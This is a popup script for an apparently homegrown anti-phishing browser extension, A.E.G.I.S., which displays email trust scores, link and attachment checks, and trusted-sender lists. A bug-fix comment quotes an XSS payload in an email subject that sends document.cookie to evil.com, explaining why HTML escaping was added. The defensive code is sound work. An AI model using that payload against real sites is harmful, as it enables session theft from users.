const OUTCOME_COLORS = {
  SAFE_INBOX: "#1e7d4b",
  WARNING_BANNER: "#c9962c",
  QUARANTINE: "#c0392b"
};
const OUTCOME_LABELS = {
  SAFE_INBOX: "Safe Inbox",
  WARNING_BANNER: "Inbox + Warning",
  QUARANTINE: "Quarantine"
};
const CATEGORY_LABELS = { sender: "Sender", content: "Content", links: "Links", attachments: "Attachments", platform: "Platform" };
const CATEGORY_ICONS = { sender: "🪪", content: "📝", links: "🔗", attachments: "📎", platform: "🏳️" };

// BUG FIX (round-7, security): every place below that builds HTML via a
// template string and inserts it with .innerHTML now escapes user/attacker
// -controlled text first. This popup previously inserted the raw email
// subject, link anchor text, and sender address straight into innerHTML.
// All three are attacker-controlled — an email's Subject header or a
// link's visible text is read via .textContent (which decodes entities),
// stored as-is, and was later re-inserted as literal HTML. A subject like
// `Hi <img src=x onerror=fetch('https://evil.com/x?c='+document.cookie)>`
// would execute inside this popup's page — which has chrome.storage and
// chrome.tabs access — the moment the popup opened. escapeHtml() below
// neutralizes the five characters that matter for breaking out of text
// content in HTML.
function escapeHtml(str) {
  return String(str == null ? "" : str).replace(/[&<>"']/g, ch => (
    { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[ch]
  ));
}

const contentEl = document.getElementById("content");
const scanBtn = document.getElementById("scanBtn");
const consentPanel = document.getElementById("consentPanel");
const consentEmailEl = document.getElementById("consentEmail");
const historySection = document.getElementById("historySection");
const historyList = document.getElementById("historyList");
const autoScanCheckbox = document.getElementById("autoScanCheckbox");
const autoScanListCheckbox = document.getElementById("autoScanListCheckbox");
const zoneList = document.getElementById("zoneList");
const zoneEmpty = document.getElementById("zoneEmpty");
const dangerCountEl = document.getElementById("dangerCount");
const moderateCountEl = document.getElementById("moderateCount");
const trustedSenderList = document.getElementById("trustedSenderList");
const trustedSenderEmpty = document.getElementById("trustedSenderEmpty");

let activeTabId = null;
let currentEmail = null;
let currentSubject = "";
let currentZone = "danger";
let currentResult = null;
const ENGINE_VERSION = chrome.runtime.getManifest().version;

// ---------- Tab navigation ----------

document.querySelectorAll(".pd-tab").forEach(tabBtn => {
  tabBtn.addEventListener("click", () => {
    document.querySelectorAll(".pd-tab").forEach(b => b.classList.remove("pd-tab-active"));
    document.querySelectorAll(".pd-tab-panel").forEach(p => p.classList.remove("pd-tab-panel-active"));
    tabBtn.classList.add("pd-tab-active");
    document.getElementById(`tab-${tabBtn.dataset.tab}`).classList.add("pd-tab-panel-active");
    if (tabBtn.dataset.tab === "zones") renderZoneList();
  });
});

document.querySelectorAll(".pd-zone-btn").forEach(btn => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".pd-zone-btn").forEach(b => b.classList.remove("pd-zone-btn-active"));
    btn.classList.add("pd-zone-btn-active");
    currentZone = btn.dataset.zone;
    renderZoneList();
  });
});

// ---------- Gauge (speedometer) ----------

function buildGaugeSVG(score) {
  const angle = 180 - (score / 100) * 180;
  const rad = (angle * Math.PI) / 180;
  const cx = 90, cy = 90, r = 72;
  const needleX = cx + r * Math.cos(rad);
  const needleY = cy - r * Math.sin(rad);

  const arc = (startAngle, endAngle, color) => {
    const toXY = (deg) => {
      const a = (deg * Math.PI) / 180;
      return [cx + r * Math.cos(a), cy - r * Math.sin(a)];
    };
    const [x1, y1] = toXY(startAngle);
    const [x2, y2] = toXY(endAngle);
    const largeArc = Math.abs(startAngle - endAngle) > 180 ? 1 : 0;
    return `<path d="M ${x1} ${y1} A ${r} ${r} 0 ${largeArc} 0 ${x2} ${y2}" stroke="${color}" stroke-width="16" fill="none" stroke-linecap="round"/>`;
  };

  return `
    <svg viewBox="0 0 180 100" width="180" height="100">
      ${arc(180, 108, "#c0392b")}
      ${arc(108, 72, "#c9962c")}
      ${arc(72, 0, "#1e7d4b")}
      <line x1="${cx}" y1="${cy}" x2="${needleX}" y2="${needleY}" stroke="#182a4e" stroke-width="4" stroke-linecap="round"/>
      <circle cx="${cx}" cy="${cy}" r="6" fill="#182a4e"/>
    </svg>
  `;
}

// ---------- Home tab rendering ----------

function renderSummaryRows(summary) {
  if (!summary) return "";
  return Object.entries(summary)
    .filter(([, items]) => items && items.length > 0)
    .map(([key, items]) => `
      <div class="pd-summary-row">
        <span class="pd-summary-label">${CATEGORY_ICONS[key] || ""} ${CATEGORY_LABELS[key] || key}</span>
        <ul class="pd-summary-items">${items.map(i => `<li>${escapeHtml(i.label)}${typeof i.delta === "number" ? ` <strong class="pd-score-delta">${i.delta > 0 ? "+" : ""}${i.delta}</strong>` : ""}</li>`).join("")}</ul>
      </div>
    `).join("");
}

function renderStats(stats) {
  if (!stats) return "";
  const ageText = typeof stats.senderDomainAgeDays === "number"
    ? stats.senderDomainAgeDays + " days"
    : "Unknown";
  const seenText = typeof stats.senderFirstSeenDays === "number"
    ? (stats.senderFirstSeenDays === 0 ? "First time seen by A.E.G.I.S." : `${stats.senderFirstSeenDays} day(s)`)
    : "Unknown";
  return `
    <div class="pd-summary-row">
      <span class="pd-summary-label">📊 Stats</span>
      <ul class="pd-summary-items">
        <li>Links scanned: ${stats.linksScanned} · unique risky links: ${stats.riskyLinks ?? stats.linksFlagged ?? 0} · risk signals: ${stats.linkRiskSignals ?? stats.linksFlagged ?? 0}</li>
        <li>Attachments scanned: ${stats.attachmentsScanned} · flagged: ${stats.attachmentsFlagged}</li>
        <li>Sender domain age: ${ageText}</li>
        <li>Known to A.E.G.I.S. for: ${seenText}</li>
        <li>Risk phrases matched: ${stats.contentPhraseCount}</li>
        <li>Severity: ${stats.severity}</li>
      </ul>
    </div>
  `;
}

function renderScoreCalculation(result) {
  const deductions = (result.breakdown || []).filter(item => typeof item.delta === "number" && item.delta < 0);
  const rows = deductions.map(item => `
    <li><span>${escapeHtml(item.label)}</span><strong>${item.delta}</strong></li>
  `).join("");
  return `
    <div class="pd-dashboard-section pd-calculation-section">
      <h2>🧮 How the score was calculated</h2>
      <ul class="pd-calculation-list">
        <li><span>Starting trust score</span><strong>100</strong></li>
        ${rows || '<li><span>No deductions applied</span><strong>0</strong></li>'}
        <li class="pd-calculation-total"><span>Final trust score</span><strong>${result.score}</strong></li>
      </ul>
      ${result.isKnownContact ? '<p class="muted small">Trusted sender reputation was accepted, while links, message content and attachments were still checked.</p>' : ''}
    </div>
  `;
}

// ---------- Authentication badges (SPF / DKIM / DMARC) ----------

const AUTH_BADGE_META = {
  pass: { cls: "pd-auth-pass", label: "Pass" },
  fail: { cls: "pd-auth-fail", label: "Not published" },
  none: { cls: "pd-auth-warn", label: "Monitor only" },
  quarantine: { cls: "pd-auth-pass", label: "Quarantine policy" },
  reject: { cls: "pd-auth-pass", label: "Reject policy" },
  published: { cls: "pd-auth-pass", label: "Published" },
  unknown: { cls: "pd-auth-unknown", label: "Unknown" },
  unavailable: { cls: "pd-auth-unknown", label: "Not available" }
};

function authBadge(name, status) {
  const meta = AUTH_BADGE_META[status] || AUTH_BADGE_META.unknown;
  return `<div class="pd-auth-chip ${meta.cls}"><span class="pd-auth-name">${name}</span><span class="pd-auth-status">${meta.label}</span></div>`;
}

function renderAuthSection(stats) {
  if (!stats) return "";
  return `
    <div class="pd-dashboard-section">
      <h2>🔐 Domain authentication posture</h2>
      <div class="pd-auth-row">
        ${authBadge("SPF", stats.spfStatus)}
        ${authBadge("DKIM", stats.dkimStatus)}
        ${authBadge("DMARC", stats.dmarcStatus)}
      </div>
      <p class="muted small pd-auth-note">“Published” confirms that the domain advertises an SPF/DMARC policy; it does not prove this individual message passed authentication. DKIM and per-message SPF/DMARC alignment require raw message headers, which are not available to this client-side version.</p>
    </div>
  `;
}

// ---------- Attachment analysis ----------

function renderAttachmentsSection(result) {
  const atts = result.attachments;
  if (!atts || atts.length === 0) return "";
  return `
    <div class="pd-dashboard-section">
      <h2>📎 Attachments (${atts.length})</h2>
      <ul class="breakdown">
        ${atts.slice(0, 10).map(a => `<li>${escapeHtml(a.name || "")}</li>`).join("")}
      </ul>
    </div>
  `;
}

function renderResult(result) {
  currentResult = result;
  const color = OUTCOME_COLORS[result.outcome] || "#8a93a3";
  const label = OUTCOME_LABELS[result.outcome] || result.outcome;
  const v = result.verdict || {};
  const stats = result.stats || {};
  const coverage = result.scanCoverage || {
    mode: result.senderAddressUnavailable ? "partial" : "full",
    completed: result.senderAddressUnavailable ? ["Message content", "Links", "Attachment filenames"] : ["Sender", "Domain posture", "Content", "Links", "Attachments"],
    unavailable: result.senderAddressUnavailable ? ["Sender identity", "Domain posture", "Domain age"] : []
  };
  const coverageLabel = coverage.mode === "partial" ? "Partial scan" : coverage.mode === "trusted" ? "Trusted-sender scan" : "Full scan";

  const linksHtml = (result.links && result.links.length)
    ? `<div class="pd-dashboard-section pd-links-section">
        <h2>🔗 Link reputation &amp; destination check (${result.links.length})</h2>
        <ul class="breakdown">
          ${result.links.slice(0, 8).map(l => {
            let host = l.href || l;
            try { host = new URL(l.href || l).hostname; } catch (e) {}
            const textPart = l.text ? ` — anchor text: "${escapeHtml(l.text.slice(0, 30))}"` : "";
            return `<li><span class="pd-link-host">${escapeHtml(host)}</span>${textPart}</li>`;
          }).join("")}
        </ul>
      </div>`
    : "";

  contentEl.innerHTML = `
    <div class="sender">${escapeHtml(result.senderLabel || result.email)}</div>
    ${result.senderAddressUnavailable ? '<p class="pd-partial-scan-note">Partial scan: Outlook hid the sender address in this view, so domain checks were unavailable.</p>' : ''}
    <div class="pd-coverage-card ${coverage.mode === "partial" ? "pd-coverage-partial" : ""}">
      <strong>${coverageLabel}</strong>
      <span>${coverage.completed.length} checks completed${coverage.unavailable.length ? ` · ${coverage.unavailable.length} unavailable` : ""}</span>
      <span>${typeof result.scanDurationMs === "number" ? `Completed in ${result.scanDurationMs} ms` : "Duration unavailable"}</span>
      <small>Checked: ${coverage.completed.map(escapeHtml).join(" · ")}</small>
      ${coverage.unavailable.length ? `<small>Unavailable: ${coverage.unavailable.map(escapeHtml).join(" · ")}</small>` : ""}
    </div>
    <div class="pd-gauge-wrap">
      ${buildGaugeSVG(result.score)}
      <div class="pd-gauge-score" style="color:${color}">${result.score}</div>
      <div class="pd-gauge-label" style="color:${color}">${label}</div>
    </div>
    <div class="pd-verdict-box" style="border-color:${color}">
      <span class="pd-verdict-icon">${v.icon || ""}</span>
      <span><strong>${v.title || ""}</strong> — ${v.message || ""}</span>
    </div>
    ${renderAuthSection(stats)}
    ${renderScoreCalculation(result)}
    <div class="pd-dashboard-section">
      <h2>🕵️ Risk factor breakdown</h2>
      <div class="pd-summary-rows">${renderSummaryRows(result.summary)}${renderStats(stats)}</div>
    </div>
    ${linksHtml}
    ${renderAttachmentsSection(result)}
    <div class="pd-result-actions">
      ${result.isKnownContact ? '<button id="removeCurrentTrustBtn" class="pd-btn" type="button">Remove trust</button>' : ''}
      <button id="exportReportBtn" class="pd-btn pd-btn-primary" type="button">Export scan report</button>
    </div>
  `;
  document.getElementById("removeCurrentTrustBtn")?.addEventListener("click", () => removeTrust(result.email, true));
  document.getElementById("exportReportBtn")?.addEventListener("click", () => exportScanReport(result));
  scanBtn.textContent = "Rescan this email";
}

async function removeTrust(email, rescanCurrent = false) {
  const latest = await chrome.storage.local.get(["contactWhitelist", "scanResultsByEmail"]);
  const updated = (latest.contactWhitelist || []).filter(itemEmail => itemEmail.toLowerCase() !== email.toLowerCase());
  const results = latest.scanResultsByEmail || {};
  delete results[email.toLowerCase()];
  await chrome.storage.local.set({ contactWhitelist: updated, scanResultsByEmail: results });
  await chrome.storage.local.remove("lastScan");
  await renderTrustedSenders();
  if (rescanCurrent && activeTabId && currentEmail?.toLowerCase() === email.toLowerCase()) {
    renderEmpty("Trust removed. Rescanning with normal sender checks…");
    chrome.tabs.sendMessage(activeTabId, { type: "MANUAL_SCAN", email: currentEmail, subject: currentSubject }, loadAndRenderCurrentEmail);
  }
}

function exportScanReport(result) {
  const linkHosts = (result.links || []).map(link => {
    try { return new URL(link.href || link).hostname; } catch (e) { return "unparseable-link"; }
  });
  const report = {
    product: "A.E.G.I.S.",
    version: ENGINE_VERSION,
    exportedAt: new Date().toISOString(),
    sender: result.senderAddressUnavailable ? result.senderLabel : result.email,
    subject: result.subject || currentSubject,
    coverage: result.scanCoverage || { mode: result.senderAddressUnavailable ? "partial" : "full" },
    scanDurationMs: result.scanDurationMs ?? null,
    score: result.score,
    outcome: result.outcome,
    verdict: result.verdict,
    deductions: (result.breakdown || []).filter(item => typeof item.delta === "number" && item.delta < 0),
    statistics: result.stats,
    linkHosts,
    attachmentNames: (result.attachments || []).map(item => item.name || "unnamed")
  };
  const blob = new Blob([JSON.stringify(report, null, 2)], { type: "application/json" });
  const url = URL.createObjectURL(blob);
  const anchor = document.createElement("a");
  anchor.href = url;
  anchor.download = `AEGIS-scan-report-${Date.now()}.json`;
  anchor.click();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

function renderScanFailure(diagnostic) {
  currentResult = null;
  contentEl.innerHTML = `
    <div class="pd-failure-card">
      <h2>⚠️ Scan could not be completed</h2>
      <p>A.E.G.I.S. could not read the expected message structure. Retry the scan or copy diagnostics for troubleshooting.</p>
      <div class="pd-result-actions">
        <button id="retryFailedScanBtn" class="pd-btn pd-btn-primary" type="button">Retry scan</button>
        <button id="copyDiagnosticsBtn" class="pd-btn" type="button">Copy diagnostics</button>
      </div>
    </div>
  `;
  document.getElementById("retryFailedScanBtn").addEventListener("click", () => {
    renderEmpty("Retrying scan…");
    chrome.tabs.sendMessage(activeTabId, { type: "MANUAL_SCAN", email: currentEmail, subject: currentSubject }, loadAndRenderCurrentEmail);
  });
  document.getElementById("copyDiagnosticsBtn").addEventListener("click", async (event) => {
    const safeDiagnostic = { ...diagnostic, email: diagnostic.email ? "[redacted]" : undefined, subject: diagnostic.subject ? "[redacted]" : undefined };
    const text = JSON.stringify(safeDiagnostic, null, 2);
    try {
      await navigator.clipboard.writeText(text);
      event.target.textContent = "Copied";
    } catch (error) {
      window.prompt("Copy these diagnostics:", text);
    }
  });
}

async function renderTrustedSenders() {
  const { contactWhitelist = [] } = await chrome.storage.local.get("contactWhitelist");
  trustedSenderList.innerHTML = "";
  trustedSenderEmpty.classList.toggle("pd-hidden", contactWhitelist.length > 0);
  for (const email of contactWhitelist.sort((a, b) => a.localeCompare(b))) {
    const item = document.createElement("li");
    item.className = "pd-trusted-item";
    const label = document.createElement("span");
    label.textContent = email;
    const remove = document.createElement("button");
    remove.type = "button";
    remove.className = "pd-btn pd-remove-trust";
    remove.textContent = "Remove trust";
    remove.addEventListener("click", () => removeTrust(email, false));
    item.append(label, remove);
    trustedSenderList.appendChild(item);
  }
}

function renderEmpty(msg) {
  contentEl.innerHTML = `<p class="muted">${msg}</p>`;
}

async function renderHistory(email) {
  const { dangerZoneLog = [] } = await chrome.storage.local.get("dangerZoneLog");
  const past = dangerZoneLog.filter(h => h.email.toLowerCase() === email.toLowerCase());
  if (past.length === 0) {
    historySection.classList.add("pd-hidden");
    return;
  }
  historySection.classList.remove("pd-hidden");
  historyList.innerHTML = past
    .slice(0, 10)
    .map(h => `<li>Flagged at score ${h.score}/100<span class="pd-history-date">${new Date(h.ts).toLocaleString()}</span></li>`)
    .join("");
}

// Issue #6 fix: look up the per-email result map instead of a single
// global "last write wins" key, and render directly, called both on
// popup init and whenever storage changes while the popup stays open.
async function loadAndRenderCurrentEmail() {
  if (!currentEmail) return;
  const { scanResultsByEmail = {} } = await chrome.storage.local.get("scanResultsByEmail");
  const result = scanResultsByEmail[currentEmail.toLowerCase()];
  if (result && result.engineVersion === ENGINE_VERSION && result.subjectKey === String(currentSubject || "").trim().toLowerCase()) {
    renderResult(result);
    renderHistory(currentEmail);
    renderZoneList();
  }
}

// ---------- Zones tab rendering ----------

async function renderZoneList() {
  const { dangerZoneLog = [], moderateZoneLog = [] } = await chrome.storage.local.get(["dangerZoneLog", "moderateZoneLog"]);
  dangerCountEl.textContent = dangerZoneLog.length;
  moderateCountEl.textContent = moderateZoneLog.length;

  const items = currentZone === "danger" ? dangerZoneLog : moderateZoneLog;
  if (items.length === 0) {
    zoneList.innerHTML = "";
    zoneEmpty.classList.remove("pd-hidden");
    return;
  }
  zoneEmpty.classList.add("pd-hidden");
  zoneList.innerHTML = items.map((item, index) => `
    <li class="pd-zone-item ${currentZone === "moderate" ? "pd-zone-item-moderate" : ""}">
      <div class="pd-zone-item-email">${escapeHtml(item.email)}</div>
      <div class="pd-zone-item-subject">${escapeHtml(item.subject) || "(no subject captured)"}</div>
      <div class="pd-zone-item-meta">
        <span>Score: ${item.score}/100</span>
        <span>${new Date(item.ts).toLocaleString()}</span>
      </div>
      <button class="pd-zone-delete pd-btn" data-index="${index}" type="button">Delete</button>
    </li>
  `).join("");
  zoneList.querySelectorAll(".pd-zone-delete").forEach(button => {
    button.addEventListener("click", async () => {
      const key = currentZone === "danger" ? "dangerZoneLog" : "moderateZoneLog";
      const stored = await chrome.storage.local.get(key);
      const updated = stored[key] || [];
      updated.splice(Number(button.dataset.index), 1);
      await chrome.storage.local.set({ [key]: updated });
    });
  });
}

document.getElementById("clearZoneBtn").addEventListener("click", async () => {
  const key = currentZone === "danger" ? "dangerZoneLog" : "moderateZoneLog";
  await chrome.storage.local.set({ [key]: [] });
});

// ---------- Live updates while popup is open ----------
// Fixes the "stuck on Scanning…" issue: previously the popup checked
// storage exactly once at open time. If the scan hadn't finished yet (or
// belonged to a different message in a thread), it never updated again.
chrome.storage.onChanged.addListener((changes, area) => {
  if (area !== "local") return;
  if (changes.scanResultsByEmail) loadAndRenderCurrentEmail();
  if (changes.dangerZoneLog || changes.moderateZoneLog) renderZoneList();
  if (changes.contactWhitelist) renderTrustedSenders();
  if (changes.lastScanError?.newValue && currentEmail && changes.lastScanError.newValue.email === currentEmail) {
    renderScanFailure(changes.lastScanError.newValue);
  }
});

// ---------- Init ----------

async function init() {
  // BUG FIX (round-13): the About tab's version string was a hand-typed
  // literal in popup.html ("Version 0.12.0") that nobody remembered to bump
  // alongside manifest.json's real version — the two drifted apart (About
  // tab: 0.12.0 vs. the manifest / chrome://extensions "unpacked" version,
  // which was already several releases ahead). chrome.runtime.getManifest()
  // reads the actual installed manifest at runtime, so this can now never
  // go stale again — there is exactly one source of truth (manifest.json's
  // "version" field) and every surface that shows a version reads from it.
  const versionEl = document.getElementById("aboutVersion");
  if (versionEl) versionEl.textContent = chrome.runtime.getManifest().version;

  // Issue #10: auto-scan (including URL scanning) now defaults ON, matching
  // content.js, so the open message scans itself without a click.
  const { autoScanEnabled = true, autoScanListEnabled = true } =
    await chrome.storage.local.get(["autoScanEnabled", "autoScanListEnabled"]);
  autoScanCheckbox.checked = autoScanEnabled;
  autoScanListCheckbox.checked = autoScanListEnabled;

  const [tab] = await chrome.tabs.query({ active: true, currentWindow: true });
  if (!tab) return renderEmpty("Open Gmail or Outlook Web to get started.");
  activeTabId = tab.id;

  chrome.tabs.sendMessage(tab.id, { type: "GET_OPEN_EMAILS" }, async (response) => {
    if (chrome.runtime.lastError || !response || !response.emails || response.emails.length === 0) {
      renderEmpty("Open an email in Gmail or Outlook to see its trust score here.");
      return;
    }
    const currentMessage = response.messages?.[0] || { email: response.emails[0], subject: "" };
    currentEmail = currentMessage.email;
    currentSubject = currentMessage.subject || "";

    const { scanResultsByEmail = {}, lastScanError = null } = await chrome.storage.local.get(["scanResultsByEmail", "lastScanError"]);
    const existing = scanResultsByEmail[currentEmail.toLowerCase()];
    if (existing && existing.engineVersion === ENGINE_VERSION && existing.subjectKey === currentSubject.trim().toLowerCase()) {
      renderResult(existing);
    } else if (lastScanError && lastScanError.email === currentEmail) {
      renderScanFailure(lastScanError);
    } else if (autoScanEnabled) {
      renderEmpty("Scanning sender, message content, links and public domain records…");
    } else {
      renderEmpty("Not yet scanned. Click the header inside the email, or use the Scan tab below, to check it.");
    }
    renderHistory(currentEmail);
  });

  renderZoneList();
  renderTrustedSenders();
}

// ---------- Scan + consent flow ----------

scanBtn.addEventListener("click", () => {
  if (!currentEmail) return;
  consentEmailEl.textContent = currentEmail;
  consentPanel.classList.remove("pd-hidden");
});

document.getElementById("consentDeny").addEventListener("click", () => {
  consentPanel.classList.add("pd-hidden");
});

document.getElementById("consentAllow").addEventListener("click", () => {
  consentPanel.classList.add("pd-hidden");
  renderEmpty("Scanning sender, message content, links and public domain records…");
  chrome.tabs.sendMessage(activeTabId, { type: "MANUAL_SCAN", email: currentEmail, subject: currentSubject }, async () => {
    await loadAndRenderCurrentEmail();
  });
});

// ---------- Settings ----------

autoScanCheckbox.addEventListener("change", () => {
  chrome.storage.local.set({ autoScanEnabled: autoScanCheckbox.checked });
});

autoScanListCheckbox.addEventListener("change", () => {
  chrome.storage.local.set({ autoScanListEnabled: autoScanListCheckbox.checked });
});

const clearCacheBtn = document.getElementById("clearCacheBtn");
if (clearCacheBtn) {
  clearCacheBtn.addEventListener("click", async () => {
    // Clears only the per-sender score cache (scanResultsByEmail/lastScan) —
    // deliberately NOT contactWhitelist, so trusted contacts stay trusted.
    // Useful after a fix that changes how a sender is identified: an old,
    // wrongly-keyed cache entry from before the fix can otherwise keep
    // showing a stale score for that sender indefinitely, since this cache
    // has no TTL (it's pruned by count, not by age).
    await chrome.storage.local.remove(["scanResultsByEmail", "lastScan"]);
    clearCacheBtn.textContent = "Cleared";
    clearCacheBtn.disabled = true;
    setTimeout(() => {
      clearCacheBtn.textContent = "Clear scan cache";
      clearCacheBtn.disabled = false;
    }, 1500);
    if (currentEmail) await loadAndRenderCurrentEmail();
  });
}

init();
